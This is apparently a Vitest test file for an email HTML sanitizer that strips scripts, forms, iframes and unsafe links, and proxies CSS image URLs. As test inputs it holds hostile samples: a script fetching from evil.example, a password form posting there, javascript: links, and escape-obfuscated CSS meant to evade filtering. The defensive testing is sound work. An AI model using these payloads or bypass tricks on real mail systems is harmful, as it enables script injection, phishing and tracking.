import { describe, expect, test } from "vitest"

import { sanitizeEmailHtml } from "./sanitize.js"

// Resolvers used across cases: cid parts map to a capability URL, remote
// images map to the proxy. Returning null means "no such part" / "refused".
const resolvers = {
  resolveCid: (cid: string) =>
    cid === "qr@example.org"
      ? "https://mcp.example.org/attachments/tkt1"
      : null,
  resolveRemote: (url: string) =>
    url.startsWith("https://")
      ? `https://mcp.example.org/image-proxy/tkt2?src=${encodeURIComponent(url)}`
      : null,
}

describe("sanitizeEmailHtml", () => {
  test("strips script tags and inline event handlers", () => {
    const out = sanitizeEmailHtml(
      '<div onclick="steal()">hi</div><script>fetch("https://evil.example/x")</script>',
      resolvers,
    )
    expect(out).not.toContain("script")
    expect(out).not.toContain("onclick")
    expect(out).toContain("hi")
  })

  test("removes forms and inputs", () => {
    const out = sanitizeEmailHtml(
      '<form action="https://evil.example"><input name="pw"><button>go</button></form>',
      resolvers,
    )
    expect(out).not.toContain("<form")
    expect(out).not.toContain("<input")
    expect(out).not.toContain("<button")
  })

  test("rewrites cid: images to the resolved capability URL", () => {
    const out = sanitizeEmailHtml(
      '<img src="cid:qr@example.org" alt="qr">',
      resolvers,
    )
    expect(out).toContain('src="https://mcp.example.org/attachments/tkt1"')
    expect(out).toContain('alt="qr"')
  })

  test("rewrites remote https images to the proxy URL", () => {
    const out = sanitizeEmailHtml(
      '<img src="https://cdn.example.com/banner.png">',
      resolvers,
    )
    expect(out).toContain(
      'src="https://mcp.example.org/image-proxy/tkt2?src=https%3A%2F%2Fcdn.example.com%2Fbanner.png"',
    )
    expect(out).not.toContain('cdn.example.com/banner.png"')
  })

  test("keeps raster data: URI images untouched", () => {
    const src = "data:image/png;base64,iVBORw0KGgo="
    const out = sanitizeEmailHtml(`<img src="${src}">`, resolvers)
    expect(out).toContain(`src="${src}"`)
  })

  test("drops SVG data: URIs — the one image subtype that can carry script", () => {
    const out = sanitizeEmailHtml(
      '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=">',
      resolvers,
    )
    expect(out).not.toContain("<img")
  })

  test("keeps resolver-minted http URLs (the dev-mode public URL is http)", () => {
    const httpResolvers = {
      resolveCid: () => "http://127.0.0.1:8080/attachments/tkt1",
      resolveRemote: () => null,
    }
    const out = sanitizeEmailHtml(
      '<img src="cid:qr@example.org">',
      httpResolvers,
    )
    expect(out).toContain('src="http://127.0.0.1:8080/attachments/tkt1"')
  })

  test("matches the remote scheme without Unicode case folding", () => {
    const seen: string[] = []
    const spying = {
      resolveCid: () => null,
      resolveRemote: (url: string) => {
        seen.push(url)
        return null
      },
    }
    sanitizeEmailHtml(
      '<img src="HTTPS://a.example.com/a.png"><img src="http\u017f://b.example.com/b.png">',
      spying,
    )
    expect(seen).toEqual(["HTTPS://a.example.com/a.png"])
  })

  test("drops images the resolvers refuse", () => {
    const out = sanitizeEmailHtml(
      '<p>x</p><img src="cid:unknown@example.org"><img src="http://plain.example.com/a.png">',
      resolvers,
    )
    expect(out).not.toContain("<img")
    expect(out).toContain("<p>x</p>")
  })

  test("drops javascript: links but keeps https and mailto links", () => {
    const out = sanitizeEmailHtml(
      '<a href="javascript:alert(1)">bad</a><a href="https://tickets.example.org/t/1">View ticket</a><a href="mailto:box@example.org">write</a>',
      resolvers,
    )
    expect(out).not.toContain("javascript:")
    expect(out).toContain('href="https://tickets.example.org/t/1"')
    expect(out).toContain('href="mailto:box@example.org"')
  })

  test("keeps table layout, inline styles, and style blocks", () => {
    const out = sanitizeEmailHtml(
      "<style>.h{color:#123}</style>" +
        '<table width="600" cellpadding="0"><tr><td style="background-color:#fff" align="center">seat A1</td></tr></table>',
      resolvers,
    )
    expect(out).toContain("<style>.h{color:#123}</style>")
    expect(out).toContain('<table width="600" cellpadding="0">')
    expect(out).toContain(
      '<td style="background-color:#fff" align="center">seat A1</td>',
    )
  })

  test("strips nested iframes and objects", () => {
    const out = sanitizeEmailHtml(
      '<iframe src="https://evil.example"></iframe><object data="x"></object><p>ok</p>',
      resolvers,
    )
    expect(out).not.toContain("<iframe")
    expect(out).not.toContain("<object")
    expect(out).toContain("<p>ok</p>")
  })

  describe("CSS", () => {
    // The sender's host must never appear unencoded: the proxy URL carries it
    // only percent-encoded.
    const SENDER = "https://track.example.com"
    const proxied = (url: string) =>
      `url("https://mcp.example.org/image-proxy/tkt2?src=${encodeURIComponent(url)}")`

    test.each([
      ["background-image: url(https://track.example.com/a.png)"],
      ['background-image: url("https://track.example.com/a.png")'],
      ["background:#fff url('https://track.example.com/a.png') no-repeat"],
      ["list-style-image: URL(https://track.example.com/a.png)"],
      ['content: url( "https://track.example.com/a.png" )'],
    ])("routes %s in a style attribute through the proxy", (css) => {
      const out = sanitizeEmailHtml(
        `<td style="${css.replaceAll('"', "&quot;")}">x</td>`,
        resolvers,
      )
      expect(out).not.toContain(SENDER)
      expect(out).toContain(
        proxied("https://track.example.com/a.png").replaceAll('"', "&quot;"),
      )
    })

    test("routes url()s in a style block through the proxy", () => {
      const out = sanitizeEmailHtml(
        "<style>.hero{background:url(https://track.example.com/hero.jpg) center}" +
          "td{background-image:url('https://track.example.com/b.gif')}</style>",
        resolvers,
      )
      expect(out).not.toContain(SENDER)
      expect(out).toContain(
        `.hero{background:${proxied("https://track.example.com/hero.jpg")} center}`,
      )
      expect(out).toContain(
        `td{background-image:${proxied("https://track.example.com/b.gif")}}`,
      )
    })

    test("resolves cid: URLs and keeps raster data: URIs", () => {
      const data = "data:image/png;base64,iVBORw0KGgo="
      const out = sanitizeEmailHtml(
        `<style>a{background:url(cid:qr@example.org)}b{background:url(${data})}</style>`,
        resolvers,
      )
      expect(out).toContain(
        'a{background:url("https://mcp.example.org/attachments/tkt1")}',
      )
      expect(out).toContain(`b{background:url("${data}")}`)
    })

    test.each([
      ["data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="],
      ["http://track.example.com/a.png"],
      ['"javascript:alert(1)"'],
      ["cid:unknown@example.org"],
      ["//track.example.com/a.png"],
    ])("removes url(%s), which the resolvers refuse", (url) => {
      const out = sanitizeEmailHtml(
        `<style>a{background:url(${url}) red}</style>`,
        resolvers,
      )
      expect(out).toContain("<style>a{background:none red}</style>")
    })

    test("removes @import rules and @font-face blocks", () => {
      const out = sanitizeEmailHtml(
        '<style>@import url("https://fonts.example.com/css");@import "https://track.example.com/x.css" screen;' +
          "@font-face{font-family:F;src:url(https://fonts.example.com/f.woff2) format('woff2')}" +
          "p{font-family:F,Arial}</style>",
        resolvers,
      )
      expect(out.replaceAll(" ", "")).toBe(
        "<style>p{font-family:F,Arial}</style>",
      )
    })

    test.each([
      ['@imp@import;ort "https://track.example.com/x.css";'],
      ['@imp@font-face{}ort "https://track.example.com/x.css";'],
      ["@IMP@IMPORT x;ORT 'https://track.example.com/x.css';"],
    ])("removing a rule does not join %s into a new @import", (css) => {
      const out = sanitizeEmailHtml(`<style>${css}</style>`, resolvers)
      expect(out).not.toMatch(/@import/iu)
    })

    test("removes image-set() and other functions that take a bare string URL", () => {
      const out = sanitizeEmailHtml(
        '<style>a{background-image:-webkit-image-set("https://track.example.com/a.png" 1x, url(https://track.example.com/b.png) 2x)}' +
          "b{background-image:image('https://track.example.com/c.png')}" +
          'c{background-image:src("https://track.example.com/d.png")}</style>',
        resolvers,
      )
      expect(out).not.toContain("track.example.com")
    })

    test.each([
      ["an escaped letter", "u\\72l(https://track.example.com/a.png)"],
      ["a hex escape with a space", "\\75 rl(https://track.example.com/a.png)"],
      [
        "an escaped letter in the name",
        "u\\rl(https://track.example.com/a.png)",
      ],
      ["a comment in the name", "u/**/rl(https://track.example.com/a.png)"],
      ["an escaped scheme", "url(https\\3a //track.example.com/a.png)"],
      ["an escaped quote", 'url("https:\\2f\\2ftrack.example.com/a.png")'],
      ["an escaped @import", '@\\69mport "https://track.example.com/x.css";'],
      [
        "an escaped image-set",
        'image\\2d set("https://track.example.com/a.png" 1x)',
      ],
    ])("leaves no sender URL behind %s", (_, css) => {
      const out = sanitizeEmailHtml(
        `<style>a{background:${css}}</style>`,
        resolvers,
      )
      expect(out).not.toMatch(/(?<!%2F)track\.example\.com/u)
    })

    test("an escaped backslash stays escaped, so it cannot start a new escape", () => {
      const out = sanitizeEmailHtml(
        "<style>a{b:u\\5c 72l(x)}</style>",
        resolvers,
      )
      expect(out).toBe("<style>a{b:u\\5c 72l(x)}</style>")
    })

    test("a decoded </style> cannot close the style block", () => {
      const out = sanitizeEmailHtml(
        '<style>a{content:"\\3c/style\\3e<img src=https://track.example.com/a.png>"}</style>',
        resolvers,
      )
      expect(out).not.toContain("<img")
      expect(out.match(/<\/style>/gu)).toHaveLength(1)
    })

    test("keeps presentational CSS without URLs as it is", () => {
      const css =
        "body{margin:0;font-family:'Helvetica Neue',Arial,sans-serif;color:#333}" +
        "table.layout td{padding:8px 16px;border-collapse:collapse}" +
        "@media (max-width:600px){.sm\\:w-full{width:100%!important}}" +
        '.cn{font-family:"\\5FAE\\8F6F\\96C5\\9ED1"}'
      const out = sanitizeEmailHtml(`<style>${css}</style>`, resolvers)
      expect(out).toContain(css.slice(0, css.indexOf(".sm")))
      expect(out).toContain(".sm\\3a w-full{width:100%!important}")
      expect(out).toContain('.cn{font-family:"微软雅黑"}')
    })
  })
})
